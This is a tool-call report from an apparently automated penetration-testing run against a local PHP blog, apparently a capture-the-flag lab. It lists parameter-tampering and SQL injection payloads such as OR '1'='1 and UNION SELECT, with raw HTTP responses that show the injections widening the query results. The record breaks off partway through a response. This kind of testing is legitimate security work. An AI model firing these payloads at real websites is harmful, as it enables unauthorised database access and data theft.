# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: category_param_tamper_round1
- **Call ID**: 3Ktjvv81JmCnXDHbwaPIifsItPT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32873
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /?category=SeCrEt
    /?category=SECRET%00
    /?category=Secret%20
    /?category=%20Secret
    /?category[]=Secret
    /?category[]=secret&category[]=Secret
    /?category=sEcReT
    /?category=Secret%27
    /?category=Secret%27%20OR%20%271%27=%271
    /?category=secret%27%20OR%201=1--%20-
    /?category=Secret%27%20UNION%20SELECT%201,2,3--%20-
    /?category=secret%25
    /?category=Secret&Category=secret
    /?category=*
    /?category=%
    /?category=all
    /?category=1%27%20or%20%271%27%3D%271
    /?id=1
    /?id=secret
    /?page=secret
redirect-times: 3
regexp-match: '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag'
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/20] /?category=SECRET%00 -> Status: 200, Size: 1515 bytes
[info] [3/20] /?category=Secret%20 -> Status: 200, Size: 1515 bytes
[info] [1/20] /?category=SeCrEt -> Status: 200, Size: 1515 bytes
[info] [4/20] /?category=%20Secret -> Status: 200, Size: 1515 bytes
[info] [5/20] /?category[]=Secret -> Status: 200, Size: 1623 bytes
[info] [6/20] /?category[]=secret&category[]=Secret -> Status: 200, Size: 1623 bytes
[info] [7/20] /?category=sEcReT -> Status: 200, Size: 1515 bytes
[info] [8/20] /?category=Secret%27 -> Status: 200, Size: 1666 bytes
[info] [9/20] /?category=Secret%27%20OR%20%271%27=%271 -> Status: 200, Size: 6352 bytes
[info] [11/20] /?category=Secret%27%20UNION%20SELECT%201,2,3--%20- -> Status: 200, Size: 1547 bytes
[info] [10/20] /?category=secret%27%20OR%201=1--%20- -> Status: 200, Size: 6352 bytes
[info] [12/20] /?category=secret%25 -> Status: 200, Size: 1515 bytes
[info] [14/20] /?category=* -> Status: 200, Size: 1515 bytes
[info] [13/20] /?category=Secret&Category=secret -> Status: 200, Size: 5630 bytes
[info] [15/20] /?category=% -> Status: 200, Size: 1515 bytes
[info] [16/20] /?category=all -> Status: 200, Size: 1515 bytes
[info] [17/20] /?category=1%27%20or%20%271%27%3D%271 -> Status: 200, Size: 6352 bytes
[info] [19/20] /?id=secret -> Status: 200, Size: 5630 bytes
[info] [18/20] /?id=1 -> Status: 200, Size: 5630 bytes
[info] [20/20] /?page=secret -> Status: 200, Size: 5630 bytes
[info] === Batch Request Summary ===
[info] Total: 20, Success: 20, Filtered: 0, Errors: 0
[info] Request #2: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #2: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #3: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #3: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #1: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #1: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #4: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #4: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #5: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #5: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #6: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #6: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #7: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #7: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #8: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #8: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #8: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #9: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #11: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #11: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #10: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #12: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #12: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #14: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #14: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #13: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #13: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #13: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #13: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #13: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #15: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #15: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #16: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #16: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #17: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #19: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #19: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #19: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #19: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #19: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #18: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #18: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #18: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #18: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #18: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #20: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #20: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #20: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #20: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Request #20: Found regexp '[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4119102255.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 20
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /?category=SECRET%00
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #3 ---
Path: /?category=Secret%20
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #1 ---
Path: /?category=SeCrEt
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #4 ---
Path: /?category=%20Secret
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #5 ---
Path: /?category[]=Secret
Status: 200
Size: 1623 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1623


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <br />
<b>Notice</b>:  Array to string conversion in <b>/var/www/html/index.php</b> on line <b>45</b><br />
<p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <br />


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <br />


--- Request #6 ---
Path: /?category[]=secret&category[]=Secret
Status: 200
Size: 1623 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1623


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <br />
<b>Notice</b>:  Array to string conversion in <b>/var/www/html/index.php</b> on line <b>45</b><br />
<p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <br />


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <br />


--- Request #7 ---
Path: /?category=sEcReT
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #8 ---
Path: /?category=Secret%27
Status: 200
Size: 1666 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1666


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
